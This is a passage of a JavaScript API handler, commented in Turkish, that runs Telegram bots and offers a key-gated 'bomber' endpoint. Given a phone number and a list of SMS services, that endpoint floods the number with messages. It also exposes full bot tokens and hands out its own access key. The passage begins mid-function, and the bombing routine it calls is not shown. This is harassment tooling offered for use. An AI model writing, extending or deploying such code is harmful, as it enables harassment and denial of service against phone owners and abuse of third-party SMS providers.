            const list = [...BOT_KEYS.entries()].map(([t, b], i) => `${i + 1}. @${b.name}`).join("\n");
            PENDING.set(`${botToken}_${chatId}`, { admin: sub });
            await tgSend(botToken, chatId, `🤖 *${sub.toUpperCase()}*\n\nHangi bot? (numarası)\n\n${list}`);
            return res.status(200).json({ ok: true });
          }
          return res.status(200).json({ ok: true });
        }
        return res.status(200).json({ ok: true });
      }

      return res.status(200).json({ ok: true });
    } catch (e) {
      return res.status(200).json({ ok: true });
    }
  }

  // ========== GET ==========
  if (apiKey === "cron") {
    const sonuc = { toplam: BOT_KEYS.size, yenilenen: 0, hata: 0 };
    for (const [bt] of BOT_KEYS.entries()) {
      try { const f = await webhookKontrolEt(bt, baseUrl); if (f) sonuc.yenilenen++; } catch { sonuc.hata++; }
    }
    return res.status(200).json({ success: true, mesaj: "Cron çalıştı", ...sonuc, zaman: new Date().toISOString() });
  }

  if (botToken) webhookKontrolEt(botToken, baseUrl).catch(() => {});

  if (apiKey === "keyolustur") return res.status(200).json({ success: true, key: _0xk });
  if (apiKey === "keykontrol") return res.status(200).json({ success: true, gecerli: true });

  // BOMBER API
  if (apiKey === "bomber") {
    if (userKey !== _0xk) return res.status(401).json({ success: false, error: "Geçersiz key" });
    const numara = req.query.numara || req.query.no;
    if (!numara) return res.status(400).json({ success: false, error: "numara parametresi gerekli" });
    const servislerParam = req.query.servisler;
    const secili = servislerParam ? String(servislerParam).split(",").map(s => s.trim()).filter(Boolean) : null;
    const sonuc = await bomberCalistir(numara, secili);
    return res.status(200).json({ success: !sonuc.error, ...sonuc });
  }

  if (apiKey === "botolustur") {
    const bt = req.query.bot_token;
    if (!bt) return res.status(400).json({ success: false, error: "Bot token gerekli" });
    const info = await tgGetMe(bt);
    if (!info) return res.status(400).json({ success: false, error: "Geçersiz bot token" });
    const wh = await tgApi(bt, "setWebhook", { url: `${baseUrl}/api/sorgu?bot=${encodeURIComponent(bt)}`, allowed_updates: ["message", "callback_query"], drop_pending_updates: true });
    if (!wh.ok) return res.status(400).json({ success: false, error: "Webhook: " + (wh.description || "") });
    BOT_KEYS.set(bt, { name: info.username, first_name: info.first_name, olusturma: new Date().toISOString(), aktif: true });
    return res.status(200).json({ success: true, bot_username: info.username, bot_name: info.first_name });
  }
  if (apiKey === "botdurdur") {
    const bt = req.query.bot_token;
    if (!bt) return res.status(400).json({ success: false, error: "Token gerekli" });
    await tgApi(bt, "deleteWebhook", {});
    return res.status(200).json({ success: true, message: "Bot durduruldu" });
  }
  if (apiKey === "botbaslat") {
    const bt = req.query.bot_token;
    if (!bt) return res.status(400).json({ success: false, error: "Token gerekli" });
    const wh = await tgApi(bt, "setWebhook", { url: `${baseUrl}/api/sorgu?bot=${encodeURIComponent(bt)}`, allowed_updates: ["message", "callback_query"] });
    return res.status(200).json({ success: wh.ok });
  }
  if (apiKey === "botsil") {
    const bt = req.query.bot_token;
    if (!bt) return res.status(400).json({ success: false, error: "Token gerekli" });
    await tgApi(bt, "deleteWebhook", {});
    BOT_KEYS.delete(bt);
    return res.status(200).json({ success: true, message: "Bot silindi" });
  }
  if (apiKey === "botlarim") {
    const list = [...BOT_KEYS.entries()].map(([t, b]) => ({
      token_kisa: t.slice(0, 15) + "...", token_tam: t, username: b.name, aktif: b.aktif !== false,
    }));
    return res.status(200).json({ success: true, toplam: list.length, botlar: list });
  }
  if (apiKey === "servisler") {
    return res.status(200).json({
      success: true, toplam: SMS_SERVICES.length,
      servisler: SMS_SERVICES.map(s => ({ key: s.key, name: s.name, icon: s.icon })),
    });
  }

  return res.status(400).json({ success: false, error: "Geçersiz API", kullanilabilir: ["bomber", "servisler", "botolustur", "botdurdur", "botbaslat", "botsil", "botlarim", "cron", "keyolustur"] });
}
